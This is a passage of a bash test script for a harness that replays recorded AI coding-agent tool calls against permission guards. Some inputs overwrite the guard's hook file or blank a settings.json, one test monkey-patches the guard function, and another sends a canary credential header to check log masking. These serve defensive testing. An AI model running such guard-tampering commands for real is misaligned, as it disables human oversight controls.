  && grep -q '^Pass → non-pass (effect, touched): ' "$T/e2.out" && grep -q '^Pass → non-pass (effect, replay): ' "$T/e2.out"
ok "#322 e2 an A/B run over a pre-#322 root and this one: both roots tabulated, the effect lists printed" $?
W "$SRC" '{key:"g", ctx:"advisor", tool:"Bash", input:{command:"gh issue view 1 --repo o/r"}, prompted:true, guard_caused:true}' | jq -e '.effect_outcome == "pass"' >/dev/null \
  && W "$SRC" '{key:"n", ctx:"advisor", tool:"Bash", input:{command:"gh issue view 1 --repo o/r"}, prompted:true, guard_caused:false}' | jq -e '.effect_outcome == "native-prompt" and .outcome == "operator"' >/dev/null
ok "#322 e3 Effect view: a guard-caused prompt whose candidate passes is pass; a native prompt stays native-prompt" $?
W "$SRC" '{key:"s", ctx:"advisor", tool:"WebFetch", input:{url:"https://no-such-host-322.dev/x"}}' | jq -e '.effect == "pass"' >/dev/null
ok "#382 e4 a WebFetch passes offline at this root (no resolver stub needed)" $?
echo '{"permissions":{"ask":["Bash(gh issue view:*)"]}}' > "$T/pol-ask.json"
jq -nc '{key:"p", ctx:"supervisor", tool:"Bash", input:{command:"gh issue view 1 --repo o/r"}, prompted:true, guard_caused:true}' \
  | python3 -I "$SRC/.claude/lib/prompt_replay.py" worker --impl "$SRC" --policy "$T/pol-ask.json" | jq -e '.effect_outcome == "native-prompt"' >/dev/null
r1=$?
mkdir -p "$T/implQ"; cp -R "$SRC/.claude" "$T/implQ/.claude"
jq '.permissions.ask += ["Bash(gh issue view:*)"]' "$SRC/.claude/settings.json" > "$T/implQ/.claude/settings.json"
W "$T/implQ" '{key:"q", ctx:"stage", tool:"Bash", input:{command:"gh issue view 1 --repo o/r"}, cwd_class:"clone", cwd_rel:".", prompted:true, guard_caused:true}' | jq -e '.effect_outcome != "pass"' >/dev/null; r2=$?
W "$SRC" '{key:"q2", ctx:"stage", tool:"Bash", input:{command:"gh issue view 1 --repo o/r"}, cwd_class:"clone", cwd_rel:".", prompted:true, guard_caused:true}' | jq -e '.effect_outcome == "pass"' >/dev/null; r3=$?
[ "$r1" = 0 ] && [ "$r2" = 0 ] && [ "$r3" = 0 ]
ok "#322 e5 an explicit ask rule still stops a read the new guard passes (non-stage and stage); without it the stage read passes" $?
W "$SRC" '{key:"o1", ctx:"advisor", tool:"Bash", input:{command:"git push origin HEAD"}}' | jq -e '.effect == "pass" and .limit == null' >/dev/null \
  && W "$T/implO" '{key:"o1", ctx:"advisor", tool:"Bash", input:{command:"git push origin HEAD"}}' | jq -e '.outcome == "pass"' >/dev/null \
  && W "$SRC" '{key:"o2", ctx:"advisor", tool:"Bash", input:{command:"git push other HEAD"}}' | jq -e '.limit == "origin not representable"' >/dev/null
ok "#322 e6 a non-stage push to origin passes at both roots; a push elsewhere is a replay limit" $?
mkdir -p "$T/h1" "$T/h2"; : > "$T/h1/.curlrc"
HOME="$T/h1" $PR run --corpus "$C" --impl "$SRC" --layer all > "$T/e7a.out" 2>&1
HOME="$T/h2" $PR run --corpus "$C" --impl "$SRC" --layer all > "$T/e7b.out" 2>&1
diff "$T/e7a.out" "$T/e7b.out" >/dev/null
ok "#322 e7 two runs whose parent HOME differs (one with a .curlrc) give identical results" $?

# --- #387: the replay fixture, through the corpus path (record → jobs_of() → worker) ------------
# Own fixture copy: these records would shift the main corpus's expected counts. A touched
# intervention comes only from the builder's sources, so each Supervisor call is also a touch-log
# record carrying its input (a transcript call alone feeds only the replay layer).
FX387="$T/fx387"; mkfx "$FX387"; L387="$FX387/main/.agents/touches/2026-11.jsonl"
S387="$FX387/home/.claude/projects/$(slug "$FX387/main")/s387.jsonl"
HK387="/Users/replay-fixture-387/AI_Coding_Starter/.claude/hooks/lib"; WT387="/private/tmp/claude-501/wt-sync387/.claude"
M2="$(printf "python3 - <<'EOF'\np='guard_team_egress_x.py'; open(p,'w').write('x')\nEOF")"
M3="python3 -c \"open('settings.json','w').write('{}')\""
echo 'ask|gh issue create --repo o/r --title x --body-file b.md' >> "$FX387/guard-corpus.txt"
k=0
for pair in "$HK387|$M2" "$WT387|$M3"; do
  k=$((k + 1)); c="${pair%%|*}"; m="${pair#*|}"
  tu S387 "2026-11-12T08:0$k:00.000Z" "$c" "t387-$k" "$m" >> "$S387"
  jq -nc --arg c "$c" --arg m "$m" --arg at "2026-11-12T08:0$k:02Z" '{at:$at, machine:"m", who:"u", where:"solo .",
    kind:"permission", what:"Bash: python3", reason:"direct", answer:"", wait_s:null,
    input:{tool:"Bash", fields:{command:$m}, cwd:$c, role:"Supervisor", session:"S387"}}' >> "$L387"
done
$PR build --sources "$FX387/sources.json" --out "$T/c387" > "$T/b387.out" 2>&1 || cat "$T/b387.out"
JOBS387="$(python3 -I -c '
import json, sys
sys.dont_write_bytecode = True
sys.path.insert(0, sys.argv[1])
import prompt_replay as p
touched = [json.loads(l) for l in open(sys.argv[2], encoding="utf-8") if l.strip()]
for j in p.jobs_of(touched, [], "touched")[0]:
    print(json.dumps(j))' "$SRC/.claude/lib" "$T/c387/touched.jsonl")"
job387() { printf '%s\n' "$JOBS387" | jq -c "select($1)"; }  # <jq condition> → the matching touched jobs
W387() { printf '%s\n' "$1" | python3 -I "$SRC/.claude/lib/prompt_replay.py" worker --impl "$SRC" --policy "$T/c387/policy.json"; }
j1="$(job387 '.fixture == "guard-corpus" and .input.command == "gh issue create --repo o/r --title x --body-file b.md"')"
[ "$(printf '%s' "$j1" | grep -c .)" = 1 ] && printf '%s' "$j1" | jq -e '.ctx == "supervisor" and .cwd_class == "main"' >/dev/null \
  && W387 "$j1" | jq -e '.effect == "operator" and (.guard | endswith("(row 5)"))' >/dev/null; r=$?
ok "#387 a guard-corpus o/r write asks (row 5) in supc ($(W387 "$j1" | jq -c '[.effect, .guard]' 2>/dev/null))" $r
j2="$(job387 '.input.command | contains("guard_team_egress_x.py")')"
[ "$(printf '%s' "$j2" | grep -c .)" = 1 ] \
  && printf '%s' "$j2" | jq -e --arg c "$HK387" '.ctx == "supervisor" and .fixture == null and .cwd_class == "other" and .cwd == $c' >/dev/null \
  && W387 "$j2" | jq -e '.effect == "deny" and (.guard | contains("(row 7)"))' >/dev/null; r=$?
ok "#387 a non-stage relative write from a starter checkout's hooks dir is row 7 ($(printf '%s' "$j2" | jq -c '[.cwd_class, .cwd]'); $(W387 "$j2" | jq -c '[.effect, .guard]' 2>/dev/null))" $r
j3="$(job387 '.input.command | contains("open('"'"'settings.json'"'"'")')"
[ "$(printf '%s' "$j3" | grep -c .)" = 1 ] \
  && printf '%s' "$j3" | jq -e --arg c "$WT387" '.ctx == "supervisor" and .cwd_class == "scratch" and .cwd == $c' >/dev/null \
  && W387 "$j3" | jq -e '.effect == "deny" and (.guard | contains("(row 7)"))' >/dev/null; r=$?
ok "#387 a write into a temp worktree's settings is row 7 ($(printf '%s' "$j3" | jq -c '[.cwd_class, .cwd]'); $(W387 "$j3" | jq -c '[.effect, .guard]' 2>/dev/null))" $r
esc="$(python3 -I -c '
import json, sys, tempfile
sys.dont_write_bytecode = True
sys.path.insert(0, sys.argv[1])
import prompt_replay as p
with open(sys.argv[3], encoding="utf-8") as fh:
    ev = p.Evaluator(sys.argv[2], json.load(fh), tempfile.mkdtemp(prefix="replay-387-"), None)
job = {"key": "esc", "ctx": "supervisor", "tool": "Bash", "input": {"command": "ls"}, "cwd_class": "other",
       "cwd_rel": "", "cwd": "/Users/replay-fixture-387/AI_Coding_Starter/../../escape-387"}
cwd = ev.remap_role(job, "supervisor", job["input"])[1]
print("contained" if cwd == ev.project_of("supervisor") else "escaped " + cwd)' "$SRC/.claude/lib" "$SRC" "$T/c387/policy.json" 2>&1)"
[ "$esc" = contained ]; r=$?
ok "#387 a recorded cwd that escapes the fixture is not mapped ($esc)" $r
# #387: only a whole absolute starter path maps into the fixture's starter; a relative
# `../AI_Coding_Starter` and the implementation root itself (a root named AI_Coding_Starter) stay.
R387="$T/r387/AI_Coding_Starter"; mkdir -p "$R387"; cp -R "$SRC/.claude" "$R387/.claude"
st="$(python3 -I -c '
import json, sys, tempfile
sys.dont_write_bytecode = True
sys.path.insert(0, sys.argv[1])
import prompt_replay as p
with open(sys.argv[3], encoding="utf-8") as fh:
    ev = p.Evaluator(sys.argv[2], json.load(fh), tempfile.mkdtemp(prefix="replay-387-"), None)
c = "ls ../AI_Coding_Starter/a /Users/replay-fixture-387/AI_Coding_Starter/b ~/Desktop/AI_Coding_Starter/c %s/d" % sys.argv[2]
job = {"key": "st", "ctx": "supervisor", "tool": "Bash", "input": {"command": c}, "cwd_class": "main", "cwd_rel": "."}
w = ev.remap_role(job, "supervisor", job["input"])[0]["command"].split()
s = ev.fx["starter"]
print("ok" if w[1:] == ["../AI_Coding_Starter/a", s + "/b", s + "/c", sys.argv[2] + "/d"] else "moved " + " ".join(w[1:]))' \
  "$SRC/.claude/lib" "$R387" "$T/c387/policy.json" 2>&1)"
[ "$st" = ok ]; r=$?
ok "#387 rework: a relative ../AI_Coding_Starter and the implementation root keep their path, an absolute starter path maps ($st)" $r
# #387: a scratch directory the corpus saw created as a git checkout (`git worktree add`)
# is a repository in the fixture, so a relative hooks write from it is row 7 again; the same write
# from a plain scratch directory passes (a scratch fixture).
SP387="/private/tmp/claude-501/-p387/s387/scratchpad"; R7W="$(printf "python3 - <<'EOF'\np='guard_team_egress_x.py'; open(p,'w').write('x')\nEOF")"
JOBS387B="$(python3 -I -c '
import json, sys
sys.dont_write_bytecode = True
sys.path.insert(0, sys.argv[1])
import prompt_replay as p
sp, w = sys.argv[2], sys.argv[3]
def rec(i, cmd, cls, rel):
    return {"id": i, "tool": "Bash", "input": {"tool_input": {"command": cmd}},
            "occurrences": [{"ctx": "unknown", "cwd_class": cls, "cwd_rel": rel, "paths": [], "count": 1}]}
rel = sp.split("/tmp/", 1)[1]
recs = [rec("r-mk", "S=%s; git -C /h/AI_Coding_Starter worktree add --no-track -b feat/x $S/clone387 HEAD" % sp, "main", "."),
        rec("r-wt", w, "scratch", rel + "/clone387/.claude/hooks/lib"),
        rec("r-plain", w, "scratch", rel + "/plain387/.claude/hooks/lib"),
        rec("r-cd", "cd %s/clone387/.claude/hooks/lib && echo x > guard_team_egress_x.py" % sp, "scratch", rel + "/plain387"),
        rec("r-abs", "echo x > %s/clone387/.claude/hooks/lib/guard_team_egress_x.py" % sp, "scratch", rel + "/plain387"),
        rec("r-main", "cd %s/clone387/.claude/hooks/lib && echo x > guard_team_egress_x.py" % sp, "main", ".")]
for j in p.jobs_of([], recs, "replay")[0]:
    print(json.dumps(j))' "$SRC/.claude/lib" "$SP387" "$R7W")"
jb() { printf '%s\n' "$JOBS387B" | jq -c "select(.key == \"$1#0\")"; }
v1="$(W387 "$(jb r-wt)" | jq -c '[.effect, .guard]' 2>/dev/null)"; v2="$(W387 "$(jb r-plain)" | jq -c '[.effect, .guard]' 2>/dev/null)"
jb r-wt | jq -e '.scratch_checkouts == ["claude-501/-p387/s387/scratchpad/clone387"]' >/dev/null \
  && jq -e '.[0] == "deny" and (.[1] | contains("(row 7)"))' <<<"$v1" >/dev/null && jq -e '.[0] == "pass"' <<<"$v2" >/dev/null; r=$?
ok "#387 rework: a relative hooks write from a scratchpad git checkout is row 7, from a plain scratch dir it passes ($v1 | $v2)" $r
# A recorded scratchpad path in the text maps where a scratch cwd is placed: a `cd` or an absolute
# path into the scratch checkout reaches its repository (row 7), as it did live.
v3="$(W387 "$(jb r-cd)" | jq -c '[.effect, .guard]' 2>/dev/null)"; v4="$(W387 "$(jb r-abs)" | jq -c '[.effect, .guard]' 2>/dev/null)"
jq -e '.[0] == "deny" and (.[1] | contains("(row 7)"))' <<<"$v3" >/dev/null \
  && jq -e '.[0] == "deny" and (.[1] | contains("(row 7)"))' <<<"$v4" >/dev/null; r=$?
ok "#387 a cd or an absolute path into a scratchpad git checkout reaches its repository: row 7 ($v3 | $v4)" $r
# A job that starts in the project and names the checkout gets its repository on its own, replayed
# alone (a fresh worker), not only after an earlier job of that scratchpad made it.
v5="$(W387 "$(jb r-main)" | jq -c '[.effect, .guard]' 2>/dev/null)"
jb r-main | jq -e '.scratch_checkouts == ["claude-501/-p387/s387/scratchpad/clone387"]' >/dev/null \
  && jq -e '.[0] == "deny" and (.[1] | contains("(row 7)"))' <<<"$v5" >/dev/null; r=$?
ok "#387 a project-cwd job naming a scratchpad checkout gets its repository alone: row 7 ($v5)" $r

# --- #320: replay fixes (plugin context, starter worktree, scratch), the split metric, pins ------
mkdir -p "$T/cfgE" "$T/cfgP/plugins/cache/x/hooks"
printf '{"enabledPlugins": {"x@y": true}}\n' > "$T/cfgP/settings.json"
printf '{"hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "node x.js"}]}]}}\n' \
  > "$T/cfgP/plugins/cache/x/hooks/hooks.json"
PCF=(--arg f "/h/x/AI_Coding_Starter-gamma-309/README.md" --argjson o '{"team":"gamma","ticket":"309"}')
a="$(CLAUDE_CONFIG_DIR="$T/cfgE" W "$SRC" "$SW" "${PCF[@]}" | jq -c '[.clearance, .clearance_class, .clearance_reason]')"
b="$(CLAUDE_CONFIG_DIR="$T/cfgP" W "$SRC" "$SW" "${PCF[@]}" | jq -c '[.clearance, .clearance_class, .clearance_reason]')"
[ -n "$a" ] && [ "$a" = "$b" ] && [ "$(jq -r '.[0]' <<<"$a")" = clearable ]
ok "#320 plugin context: the clearance column is the same on two accounts with different plugin sets ($a | $b)" $?
s1="$(W "$SRC" "$SW" --arg f "/h/x/AI_Coding_Starter-gamma-309/README.md" --argjson o '{"team":"gamma","ticket":"309"}' | jq -c '[.clearance, .clearance_class]')"
s2="$(W "$SRC" "$SW" --arg f "/h/x/AI_Coding_Starter-gamma-310/README.md" --argjson o '{"team":"gamma","ticket":"309"}' | jq -c '[.clearance, .clearance_class]')"
s3="$(W "$SRC" "$SW" --arg f "/h/x/AI_Coding_Starter-gamma-309/README.md" --argjson o 'null' | jq -c '[.clearance, .clearance_class]')"
[ "$s1" = '["clearable","starter-worktree-edit"]' ] && [ "$s2" != "$s1" ] && [ "$s3" != "$s1" ]
ok "#320 starter worktree: the run's own starter worktree is starter-worktree-edit; another ticket or no ownership is not ($s1 | $s2 | $s3)" $?
SC='{key:"sc", ctx:$c, tool:"Bash", input:{command:$m}, cwd_class:$k, cwd_rel:".", prompted:true, guard_caused:true}'
HS="/private/tmp/claude-501/-Users-x/0000/scratchpad"
p1="$(W "$SRC" "$SC" --arg c stage --arg k scratch --arg m 'curl -s -o x.json https://docs-example.dev/x' | jq -r .effect_outcome)"
p2="$(W "$SRC" "$SC" --arg c stage --arg k clone --arg m 'curl -s -o x.json https://docs-example.dev/x' | jq -r .effect_outcome)"
p3="$(W "$SRC" "$SC" --arg c advisor --arg k main --arg m "curl -s -o $HS/x.json https://docs-example.dev/x" | jq -r .effect_outcome)"
p4="$(W "$SRC" "$SC" --arg c advisor --arg k main --arg m 'curl -s -o /private/tmp/claude-501/-Users-x/0000/notes/x.json https://docs-example.dev/x' | jq -r .effect_outcome)"
[ "$p1" = pass ] && [ "$p2" = pass ] && [ "$p3" = pass ] && [ "$p4" = pass ]
ok "#382 a download to a file passes wherever the file lands — no scratch rule is left ($p1 | $p2 | $p3 | $p4)" $?
r1r="$(W "$SRC" '{key:"ra", ctx:"advisor", tool:"Bash", input:{command:"gh pr view 1 --repo o/r --json state; echo \"rc=$?\""}, prompted:true, guard_caused:true}' | jq -r '[.effect_outcome, .rule // "-"] | join(" ")')"
$PR run --corpus "$C" --impl "$SRC" --layer touched --labels "$T/l3.csv" > "$T/sm.out" 2>&1; r=$?
q="$(sed -n 's/^- Routing metric (compared with 99 %): \([0-9]*\) \/.*/\1/p' "$T/sm.out")"
s="$(sed -n 's/^- Split: mechanical pass \([0-9]*\), lead referrals \([0-9]*\), hypothetical clearances \([0-9]*\)\..*/\1 \2 \3/p' "$T/sm.out")"
[ "$r" = 0 ] && [ -n "$q" ] && [ -n "$s" ] && [ "$(echo $s | awk '{print $1 + $2 + $3}')" = "$q" ] \
  && grep -q '^- Mechanical share (lower bound of reach no human): ' "$T/sm.out"
ok "#320 split metric: the routing metric and its split (mechanical pass + lead + hypothetical = the metric) ($q | $s)" $?
n1="$(W "$SRC" "$SW" "${PCF[@]}" | jq -r '[.effect_outcome, .cleared_outcome // "-"] | join(" ")')"
[ "${n1%% *}" != pass ] && [ "${n1#* }" = supervisor-clearable ]
ok "#320 split metric: a prompt the checker alone would clear is no mechanical pass ($n1)" $?
grep -q '^| row | R1 | R3 | R4 | R5a | R5b | other-quiet | human | not-evaluable |' "$T/sm.out" && [ "$r1r" = "pass -" ]
ok "#382 rule attribution: the rule × label table is printed; the table guard names no #320 rule ($r1r)" $?
I1Q="$(sed -n 2p "$T/l3.csv" | cut -d, -f1)"
printf '%s\tR1\tpass\n' "$I1Q" > "$T/pins-bad.tsv"; printf '%s\tresidual\tresidual\n' "$I1Q" > "$T/pins-res.tsv"
$PR run --corpus "$C" --impl "$SRC" --layer touched --labels "$T/l3.csv" --pins "$T/pins-res.tsv" > "$T/pn1.out" 2>&1; r1=$?
mkdir -p "$T/implX"; cp -R "$SRC/.claude" "$T/implX/.claude"
cat >> "$T/implX/.claude/hooks/lib/guard_team_egress.py" <<'EOF'
_replay_bash_effect_x = bash_effect
def bash_effect(cmd, project, cwd=None):  # test patch: every gh read asks
    return ("ask", "x") if "gh " in cmd else _replay_bash_effect_x(cmd, project, cwd)
EOF
$PR run --corpus "$C" --impl "$SRC" --impl "$T/implX" --layer all --labels "$T/l3.csv" --pins "$T/pins-res.tsv" > "$T/pn2.out" 2>&1; r2=$?
$PR run --corpus "$C" --impl "$SRC" --layer touched --labels "$T/l3.csv" --pins "$T/pins-bad.tsv" > "$T/pn3.out" 2>&1; r4=$?
b4="$(sed -n "s/^| $I1Q | R1 | [^|]* | \([a-z-]*\) .*/\1/p" "$T/pn3.out")"
[ "$b4" = pass ] && e4=0 || e4=3
grep -q '^## Pinned entries' "$T/pn1.out" && [ "$r1" = 0 ] && [ "$r2" = 3 ] && [ -n "$b4" ] && [ "$r4" = "$e4" ]
ok "#320 pins check: residual pins pass, a pass → non-pass on B exits 3, a pinned row is judged by its B outcome ($r1 | $r2 | $r4 for B $b4)" $?
# Strict: a rule row is ok only on its expected outcome or a substitute the row names — another
# quiet outcome is no match.
o4="$([ "$b4" = lead ] && echo pass || echo lead)"
printf '%s\tR1\t%s\n' "$I1Q" "$o4" > "$T/pins-other.tsv"; printf '%s\tR1\t%s\t%s\n' "$I1Q" "$o4" "$b4" > "$T/pins-sub.tsv"
$PR run --corpus "$C" --impl "$SRC" --layer touched --labels "$T/l3.csv" --pins "$T/pins-other.tsv" > "$T/pn4.out" 2>&1; r5=$?
$PR run --corpus "$C" --impl "$SRC" --layer touched --labels "$T/l3.csv" --pins "$T/pins-sub.tsv" > "$T/pn5.out" 2>&1; r6=$?
[ "$r5" = 3 ] && grep -q "^| $I1Q | R1 | .* | off its outcome |" "$T/pn4.out" && [ "$r6" = 0 ] \
  && grep -q "^| $I1Q | R1 | .* | $o4 (or $b4) | ok (named substitute) |" "$T/pn5.out"
ok "#320 pins check: another outcome than the expected one fails, a named substitute passes ($r5 | $r6 for B $b4, expected $o4)" $?

# ---- the probe hook ----------------------------------------------------------------------------
L="$T/probe.log"
out=$(jq -nc --arg c "curl -H 'Authorization: Basic CANARYP' https://h" '{hook_event_name:"PermissionRequest", tool_name:"Bash",
  tool_input:{command:$c}, session_id:"s", agent_id:"ag1", agent_type:"general-purpose", permission_mode:"default", cwd:"/w"}' \
  | $PP hook --log "$L"); r=$? # guard-push:allow
[ "$r" = 0 ] && [ -z "$out" ] && [ "$(grep -c . "$L")" = 1 ] && ! grep -q CANARYP "$L" \
  && jq -e '.hook_event_name == "PermissionRequest" and .tool_name == "Bash" and .agent_id == "ag1" and (.keys | index("tool_input"))' "$L" >/dev/null
ok "p1 hook logs one masked line, prints nothing, exit 0" $?
out=$(printf 'not json' | $PP hook --log "$L"); r=$?
[ "$r" = 0 ] && [ -z "$out" ] && tail -n 1 "$L" | jq -e '.unreadable == true' >/dev/null
ok "p2 unreadable stdin: an unreadable line, silent, exit 0" $?
n0=$(grep -c . "$L"); printf '{}' | $PP hook --log "$L" --sleep 2 & pid=$!; seen=1
for i in 1 2 3 4 5 6 7 8 9 10; do
  if [ "$(grep -c . "$L")" -gt "$n0" ]; then kill -0 "$pid" 2>/dev/null && seen=0; break; fi; sleep 0.1
done
wait "$pid"
ok "p3 the line is written before the sleep" "$seen"
$PP claude-settings --log "$L" --timeout 5 > "$T/p4.json"; $PP codex-config --log "$L" > "$T/p4c.json"
jq -e --arg p "$SRC/.claude/lib/permission_probe.py" '(.hooks.PermissionRequest[0].hooks[0] | .type == "command" and .timeout == 5
  and (.command | contains($p))) and (.hooks.PreToolUse[0].hooks[0].command | contains("hook --log"))' "$T/p4.json" >/dev/null \
  && jq -e '.hooks.PermissionRequest and .hooks.PreToolUse' "$T/p4c.json" >/dev/null
ok "p4 claude-settings and codex-config print the fixture with the absolute probe path" $?

echo "prompt-replay-test: $pass passed"
[ "$fail" = 0 ] || { echo "prompt-replay-test: FAILED"; exit 1; }
